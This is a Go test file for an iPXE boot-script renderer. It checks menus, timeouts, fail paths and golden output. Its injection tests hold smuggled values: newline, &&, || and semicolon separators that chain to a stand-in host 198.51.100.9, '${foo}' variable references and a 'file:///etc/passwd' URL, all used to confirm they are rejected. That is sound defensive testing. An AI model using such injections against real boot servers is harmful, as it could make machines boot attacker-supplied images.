// SPDX-License-Identifier: AGPL-3.0-or-later

package ipxe

import (
	"bytes"
	"errors"
	"flag"
	"net"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/strausmann/bootpilot/internal/core"
	"github.com/strausmann/bootpilot/internal/provider"
)

var update = flag.Bool("update", false, "rewrite the golden files")

const (
	andLine        = "x && chain http://198.51.100.9/x"
	orLine         = "x || chain http://198.51.100.9/x"
	testInstallURL = "http://192.0.2.10:8081/v1/install?mac=02%3A00%3A00%3A00%3A00%3A01"
	evilLine       = "x\nchain http://198.51.100.9/evil"
)

var _ provider.BootTarget = (*Target)(nil)

func baseScript() provider.BootScript {
	return provider.BootScript{
		Title:      "node-test-01",
		MAC:        net.HardwareAddr{0x02, 0x00, 0x00, 0x00, 0x00, 0x01},
		Menu:       core.MenuKnown,
		Default:    core.DefaultLocal,
		Timeout:    30 * time.Second,
		InstallURL: testInstallURL,
		LocalBoot:  core.LocalExit0,
	}
}

func baseSpec() provider.InstallSpec {
	return provider.InstallSpec{
		Notice: []string{
			"Autoinstall for node-test-01.",
			"Report: curl -fsS -X POST http://192.0.2.10:8081/v1/report?mac=02:00:00:00:00:01",
		},
		KernelURL: "http://192.0.2.20:8082/ubuntu/vmlinuz",
		InitrdURL: "http://192.0.2.20:8082/ubuntu/initrd",
		ShimURL:   "http://192.0.2.20:8082/ubuntu/bootx64.efi",
		Cmdline: "initrd=initrd root=/dev/ram0 ramdisk_size=4194304 ip=dhcp " +
			"url=http://192.0.2.20:8082/ubuntu/live-server.iso cloud-config-url=/dev/null " +
			"autoinstall ds=nocloud;s=http://192.0.2.10:8081/v1/seed/02-00-00-00-00-01/ ---",
	}
}

func golden(t *testing.T, name, got string) {
	t.Helper()
	path := filepath.Join("testdata", name+".golden")
	if *update {
		if err := os.WriteFile(path, []byte(got), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	want, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("read golden: %v", err)
	}
	if got != string(want) {
		t.Errorf("output differs from %s\n--- got ---\n%s--- want ---\n%s", path, got, want)
	}
}

func render(t *testing.T, s provider.BootScript) string {
	t.Helper()
	var b bytes.Buffer
	if err := New().Render(&b, s); err != nil {
		t.Fatalf("Render: %v", err)
	}
	return b.String()
}

func renderInstall(t *testing.T, s provider.InstallSpec, fb provider.BootScript) string {
	t.Helper()
	var b bytes.Buffer
	if err := New().RenderInstall(&b, s, fb); err != nil {
		t.Fatalf("RenderInstall: %v", err)
	}
	return b.String()
}

func lines(s string) []string { return strings.Split(strings.TrimRight(s, "\n"), "\n") }

func TestPlatform(t *testing.T) {
	if got := New().Platform(); got != "ipxe" {
		t.Errorf("Platform() = %q, want ipxe", got)
	}
}

func TestRenderGolden(t *testing.T) {
	tests := []struct {
		name string
		edit func(*provider.BootScript)
	}{
		{"known_local_exit0", func(s *provider.BootScript) {}},
		{"known_local_exit1", func(s *provider.BootScript) { s.LocalBoot = core.LocalExit1 }},
		{"known_install", func(s *provider.BootScript) {
			s.OfferInstall = true
			s.Default = core.DefaultInstall
		}},
		{"known_confirm", func(s *provider.BootScript) {
			s.OfferInstall = true
			s.ConfirmInstall = true
		}},
		{"restricted_local", func(s *provider.BootScript) {
			s.Menu = core.MenuRestricted
			s.LocalBoot = core.LocalExit1
		}},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := baseScript()
			tt.edit(&s)
			got := render(t, s)
			if !strings.HasPrefix(got, "#!ipxe\n") {
				t.Errorf("first line is not #!ipxe: %q", lines(got)[0])
			}
			golden(t, tt.name, got)
		})
	}
}

func TestRenderLocalBootIsLastLine(t *testing.T) {
	for lb, want := range map[core.LocalBoot]string{core.LocalExit0: "exit 0", core.LocalExit1: "exit 1"} {
		for _, menu := range []core.MenuKind{core.MenuKnown, core.MenuRestricted} {
			s := baseScript()
			s.LocalBoot, s.Menu, s.OfferInstall = lb, menu, true
			l := lines(render(t, s))
			if got := l[len(l)-1]; got != want {
				t.Errorf("%s/%s: last line = %q, want %q", lb, menu, got, want)
			}
		}
	}
}

func TestRenderNeverUsesSanboot(t *testing.T) {
	s := baseScript()
	s.OfferInstall = true
	if out := render(t, s) + renderInstall(t, baseSpec(), s); strings.Contains(out, "sanboot") {
		t.Errorf("output uses sanboot:\n%s", out)
	}
}

func TestRenderTimeoutIsMilliseconds(t *testing.T) {
	s := baseScript()
	s.Timeout = 30 * time.Second
	if out := render(t, s); !strings.Contains(out, "choose --timeout 30000 ") {
		t.Errorf("timeout not rendered in milliseconds:\n%s", out)
	}
}

func TestRenderDefaultFollowsOffer(t *testing.T) {
	s := baseScript()
	s.Default = core.DefaultInstall // install is not offered: must not become the default
	if out := render(t, s); !strings.Contains(out, "--default local ") || strings.Contains(out, ":install") {
		t.Errorf("install became reachable without OfferInstall:\n%s", out)
	}
}

func TestRenderRestrictedHasNoInstall(t *testing.T) {
	s := baseScript()
	s.Menu = core.MenuRestricted
	s.OfferInstall, s.ConfirmInstall, s.Default = true, true, core.DefaultInstall
	got := strings.ToLower(render(t, s))
	for _, bad := range []string{"install", "192.0.2.10", "chain", "choose", "shell"} {
		if strings.Contains(got, bad) {
			t.Errorf("restricted script contains %q:\n%s", bad, got)
		}
	}
}

func TestRenderRejectsInjection(t *testing.T) {
	payloads := map[string]string{
		"newline_chain": evilLine, "variable": "${foo}", "dollar_and_braces": "a$b{c}d",
		"and_operator": andLine, "or_operator": orLine, "semicolon": "x; chain http://198.51.100.9/x",
	}
	for name, evil := range payloads {
		t.Run("title/"+name, func(t *testing.T) {
			s := baseScript()
			s.OfferInstall = true
			s.Title = evil
			assertSafe(t, render(t, s))
			s.Menu = core.MenuRestricted
			assertSafe(t, render(t, s))
		})
		t.Run("notice/"+name, func(t *testing.T) {
			spec := baseSpec()
			spec.Notice = []string{evil, "fine"}
			assertSafe(t, renderInstall(t, spec, baseScript()))
		})
		t.Run("fallback_title/"+name, func(t *testing.T) {
			fb := baseScript()
			fb.Title = evil
			assertSafe(t, renderInstall(t, baseSpec(), fb))
		})
		t.Run("cmdline/"+name, func(t *testing.T) {
			spec := baseSpec()
			spec.Cmdline = "autoinstall " + evil
			var b bytes.Buffer
			err := New().RenderInstall(&b, spec, baseScript())
			if !errors.Is(err, ErrInvalid) {
				t.Errorf("err = %v, want ErrInvalid", err)
			}
			assertSafe(t, b.String())
			if b.Len() != 0 {
				t.Errorf("output written despite error: %q", b.String())
			}
		})
	}
}

// assertSafe fails when the text carries a foreign command line or a variable reference other
// than the one the fixed template uses.
func assertSafe(t *testing.T, out string) {
	t.Helper()
	for _, l := range lines(out) {
		if strings.HasPrefix(l, "chain http://198.51.100.9") {
			t.Errorf("injected chain line: %q", l)
		}
		if strings.Contains(l, "198.51.100.9") &&
			!strings.HasPrefix(l, "echo ") && !strings.HasPrefix(l, "menu ") {
			t.Errorf("foreign address outside a display line: %q", l)
		}
		if strings.Contains(l, "${foo}") {
			t.Errorf("variable reference survived: %q", l)
		}
		if strings.Contains(l, "&&") {
			t.Errorf("iPXE operator && in line: %q", l)
		}
		if strings.Contains(l, "||") && !(strings.HasSuffix(l, " || goto fail") || strings.HasSuffix(l, " || goto local") ||
			l == "imgfree || echo Could not release the loaded images") ||
			strings.Count(l, "||") > 1 {
			t.Errorf("unexpected || in line: %q", l)
		}
		if strings.Contains(l, ";") && !strings.HasPrefix(l, "kernel ") {
			t.Errorf("; outside the kernel line: %q", l)
		}
		if strings.ContainsAny(l, "${}") && l != "goto ${bp_target}" {
			t.Errorf("unexpected $, { or } in line: %q", l)
		}
	}
}

func TestRenderInvalidScript(t *testing.T) {
	tests := []struct {
		name string
		edit func(*provider.BootScript)
	}{
		{"zero timeout", func(s *provider.BootScript) { s.Timeout = 0 }},
		{"sub-millisecond timeout", func(s *provider.BootScript) { s.Timeout = time.Microsecond }},
		{"negative timeout", func(s *provider.BootScript) { s.Timeout = -time.Second }},
		{"unknown local boot", func(s *provider.BootScript) { s.LocalBoot = "sanboot" }},
		{"empty local boot", func(s *provider.BootScript) { s.LocalBoot = "" }},
		{"unknown menu", func(s *provider.BootScript) { s.Menu = "other" }},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			s := baseScript()
			tt.edit(&s)
			var b bytes.Buffer
			if err := New().Render(&b, s); !errors.Is(err, ErrInvalid) {
				t.Errorf("err = %v, want ErrInvalid", err)
			}
			if b.Len() != 0 {
				t.Errorf("output written despite error: %q", b.String())
			}
		})
	}
}

func TestRenderDropsUnsafeInstallURL(t *testing.T) {
	for _, u := range []string{
		"", "ftp://192.0.2.10/x", "http://192.0.2.10/$x", "http://192.0.2.10/${x}", "//192.0.2.10/x",
		"http://192.0.2.10/a\nchain http://198.51.100.9/evil", "http://192.0.2.10/a#frag",
		"http:///x", "::not a url", "http://192.0.2.10/a?b=1&&chain",
	} {
		s := baseScript()
		s.OfferInstall, s.Default, s.InstallURL = true, core.DefaultInstall, u
		out := render(t, s)
		if strings.Contains(out, "install") || strings.Contains(out, "198.51.100.9") {
			t.Errorf("install URL %q reached the output:\n%s", u, out)
		}
	}
}

// A space in a URL is not rejected but written the way net/url writes it, as %20.
func TestURLSpaceIsEscaped(t *testing.T) {
	spec := baseSpec()
	spec.ShimURL = "http://192.0.2.20/a b"
	out := renderInstall(t, spec, baseScript())
	if !strings.Contains(out, "\nshim http://192.0.2.20/a%20b || goto fail\n") {
		t.Errorf("space not escaped:\n%s", out)
	}
}

// A pipe pair in a URL is escaped by net/url, so it cannot act as the || operator.
func TestURLPipesAreEscaped(t *testing.T) {
	spec := baseSpec()
	spec.InitrdURL = "http://192.0.2.20/a||chain"
	out := renderInstall(t, spec, baseScript())
	if !strings.Contains(out, "\ninitrd http://192.0.2.20/a%7C%7Cchain || goto fail\n") {
		t.Errorf("pipes not escaped:\n%s", out)
	}
}

// iPXE parses a leading - on an echo line as an option and aborts the script on an unknown one.
func TestNoticeNeverStartsWithADash(t *testing.T) {
	spec := baseSpec()
	spec.Notice = []string{"--- Installing ---", "-x", "--help", "-n x", "  - y", "-", "fine - dash"}
	for _, l := range lines(renderInstall(t, spec, baseScript())) {
		if strings.HasPrefix(l, "echo -") || strings.HasPrefix(l, "echo  ") {
			t.Errorf("echo line starts with an option: %q", l)
		}
	}
	if out := renderInstall(t, spec, baseScript()); !strings.Contains(out, "echo fine - dash\n") {
		t.Errorf("inner dash lost:\n%s", out)
	}
}

// A chained install script that returns successfully must not fall into the next label.
func TestInstallChainReturnGoesToLocal(t *testing.T) {
	for _, edit := range []func(*provider.BootScript){
		func(s *provider.BootScript) { s.OfferInstall = true },
		func(s *provider.BootScript) { s.OfferInstall, s.ConfirmInstall = true, true },
	} {
		s := baseScript()
		edit(&s)
		l := lines(render(t, s))
		for i, line := range l {
			if strings.HasPrefix(line, "chain ") && l[i+1] != "goto local" {
				t.Errorf("line after chain is %q, want goto local", l[i+1])
			}
		}
	}
}

func TestRenderInstallGolden(t *testing.T) {
	fb := baseScript()
	fb.OfferInstall = true
	got := renderInstall(t, baseSpec(), fb)
	golden(t, "install", got)

	l := lines(got)
	if l[0] != "#!ipxe" {
		t.Errorf("first line = %q", l[0])
	}
	idx := map[string]int{}
	for i, line := range l {
		for _, cmd := range []string{"kernel ", "initrd ", "shim ", "boot "} {
			if strings.HasPrefix(line, cmd) {
				idx[strings.TrimSpace(cmd)] = i
			}
		}
	}
	if !(idx["kernel"] < idx["initrd"] && idx["initrd"] < idx["shim"] && idx["shim"] < idx["boot"]) {
		t.Errorf("order is not kernel, initrd, shim, boot: %v", idx)
	}
	if !strings.Contains(l[idx["kernel"]], " autoinstall ds=nocloud;s=http://192.0.2.10:8081/v1/seed/") {
		t.Errorf("kernel line lost the autoinstall seed address (unmasked): %q", l[idx["kernel"]])
	}
	for _, cmd := range []string{"kernel", "initrd", "shim", "boot"} {
		if !strings.HasSuffix(l[idx[cmd]], " || goto fail") {
			t.Errorf("%s line has no failure branch: %q", cmd, l[idx[cmd]])
		}
	}
	if !strings.Contains(got, "\n:fail\n") {
		t.Errorf("no :fail branch:\n%s", got)
	}
	for _, n := range baseSpec().Notice {
		if !strings.Contains(got, "echo "+n+"\n") {
			t.Errorf("notice line %q not echoed", n)
		}
	}
}

func TestRenderInstallFallbackNeverLoopsIntoInstall(t *testing.T) {
	fb := baseScript()
	fb.OfferInstall, fb.Default = true, core.DefaultInstall
	out := renderInstall(t, baseSpec(), fb)
	_, tail, _ := strings.Cut(out, "\n:fail\n")
	if !strings.Contains(tail, "--default local ") || strings.Contains(tail, "--default install") {
		t.Errorf("fallback menu may default to install again (loop):\n%s", tail)
	}
}

// A failed attempt must release the images it loaded, or a retry from the menu piles up copies.
func TestFailPathReleasesImages(t *testing.T) {
	out := renderInstall(t, baseSpec(), baseScript())
	_, tail, _ := strings.Cut(out, "\n:fail\n")
	menu := strings.Index(tail, "\nmenu ")
	free := strings.Index(tail, "imgfree || echo ")
	if free < 0 || free > menu {
		t.Errorf("no guarded imgfree before the fallback menu:\n%s", tail)
	}
}

// Nothing between :fail and the menu may end the script when it fails: only echo lines.
func TestFailPathHasOnlyEchoBeforeMenu(t *testing.T) {
	out := renderInstall(t, baseSpec(), baseScript())
	_, tail, ok := strings.Cut(out, "\n:fail\n")
	if !ok {
		t.Fatal("no :fail branch")
	}
	for _, l := range lines(tail) {
		if strings.HasPrefix(l, "menu ") {
			return
		}
		if !strings.HasPrefix(l, "echo ") && !strings.HasPrefix(l, "imgfree || ") {
			t.Errorf("unguarded command before the fallback menu: %q", l)
		}
	}
	t.Error("fallback menu not found after :fail")
}

func TestRenderInstallFallbackRestricted(t *testing.T) {
	fb := baseScript()
	fb.Menu = core.MenuRestricted
	out := renderInstall(t, baseSpec(), fb)
	_, tail, _ := strings.Cut(out, "\n:fail\n")
	if strings.Contains(tail, "chain ") || !strings.HasSuffix(out, "exit 0\n") {
		t.Errorf("restricted fallback must only boot locally:\n%s", tail)
	}
}

func TestRenderInstallRejects(t *testing.T) {
	tests := []struct {
		name string
		edit func(*provider.InstallSpec)
	}{
		{"cmdline dollar", func(s *provider.InstallSpec) { s.Cmdline = "a=${foo}" }},
		{"cmdline brace", func(s *provider.InstallSpec) { s.Cmdline = "a={b}" }},
		{"cmdline newline", func(s *provider.InstallSpec) { s.Cmdline = "a\nb" }},
		{"cmdline carriage return", func(s *provider.InstallSpec) { s.Cmdline = "a\rb" }},
		{"cmdline tab", func(s *provider.InstallSpec) { s.Cmdline = "a\tb" }},
		{"cmdline and", func(s *provider.InstallSpec) { s.Cmdline = "a && chain http://198.51.100.9/x" }},
		{"cmdline single ampersand", func(s *provider.InstallSpec) { s.Cmdline = "a=1&b=2" }},
		{"cmdline or", func(s *provider.InstallSpec) { s.Cmdline = "a || chain http://198.51.100.9/x" }},
		{"cmdline semicolon before space", func(s *provider.InstallSpec) { s.Cmdline = "a; chain http://198.51.100.9/x" }},
		{"cmdline semicolon after space", func(s *provider.InstallSpec) { s.Cmdline = "a ;chain" }},
		{"cmdline semicolon at start", func(s *provider.InstallSpec) { s.Cmdline = ";a" }},
		{"cmdline semicolon at end", func(s *provider.InstallSpec) { s.Cmdline = "a;" }},
		{"cmdline pipe", func(s *provider.InstallSpec) { s.Cmdline = "a || b" }},
		{"cmdline quote", func(s *provider.InstallSpec) { s.Cmdline = `a="b"` }},
		{"cmdline hash", func(s *provider.InstallSpec) { s.Cmdline = "a #b" }},
		{"cmdline leading space", func(s *provider.InstallSpec) { s.Cmdline = " a" }},
		{"cmdline trailing space", func(s *provider.InstallSpec) { s.Cmdline = "a " }},
		{"cmdline double space", func(s *provider.InstallSpec) { s.Cmdline = "a  b" }},
		{"cmdline non-ASCII", func(s *provider.InstallSpec) { s.Cmdline = "a=é" }},
		{"kernel empty", func(s *provider.InstallSpec) { s.KernelURL = "" }},
		{"initrd empty", func(s *provider.InstallSpec) { s.InitrdURL = "" }},
		{"shim empty", func(s *provider.InstallSpec) { s.ShimURL = "" }},
		{"kernel dollar", func(s *provider.InstallSpec) { s.KernelURL = "http://192.0.2.20/$x" }},
		{"kernel double ampersand", func(s *provider.InstallSpec) { s.KernelURL = "http://192.0.2.20/a?b=1&&c=2" }},
		{"kernel scheme", func(s *provider.InstallSpec) { s.KernelURL = "file:///etc/passwd" }},
		{"initrd newline", func(s *provider.InstallSpec) { s.InitrdURL = "http://192.0.2.20/a\nboot" }},
		{"shim userinfo", func(s *provider.InstallSpec) { s.ShimURL = "http://user:pw@192.0.2.20/a" }},
		{"shim brace", func(s *provider.InstallSpec) { s.ShimURL = "http://192.0.2.20/a?b={c}" }},
		{"shim fragment", func(s *provider.InstallSpec) { s.ShimURL = "http://192.0.2.20/a#b" }},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			spec := baseSpec()
			tt.edit(&spec)
			var b bytes.Buffer
			if err := New().RenderInstall(&b, spec, baseScript()); !errors.Is(err, ErrInvalid) {
				t.Errorf("err = %v, want ErrInvalid", err)
			}
			if b.Len() != 0 {
				t.Errorf("output written despite error: %q", b.String())
			}
		})
	}
}

func TestRenderInstallRejectsBadFallback(t *testing.T) {
	fb := baseScript()
	fb.Timeout = 0
	var b bytes.Buffer
	if err := New().RenderInstall(&b, baseSpec(), fb); !errors.Is(err, ErrInvalid) || b.Len() != 0 {
		t.Errorf("err = %v, output %q", err, b.String())
	}
}

func TestRenderInstallAllowsEmptyCmdline(t *testing.T) {
	spec := baseSpec()
	spec.Cmdline = ""
	out := renderInstall(t, spec, baseScript())
	if !strings.Contains(out, "\nkernel http://192.0.2.20:8082/ubuntu/vmlinuz || goto fail\n") {
		t.Errorf("empty command line left a stray space:\n%s", out)
	}
}

type failWriter struct{}

var errWrite = errors.New("write failed")

func (failWriter) Write([]byte) (int, error) { return 0, errWrite }

func TestWriteErrorsAreReturned(t *testing.T) {
	if err := New().Render(failWriter{}, baseScript()); !errors.Is(err, errWrite) {
		t.Errorf("Render err = %v, want errWrite", err)
	}
	if err := New().RenderInstall(failWriter{}, baseSpec(), baseScript()); !errors.Is(err, errWrite) {
		t.Errorf("RenderInstall err = %v, want errWrite", err)
	}
}
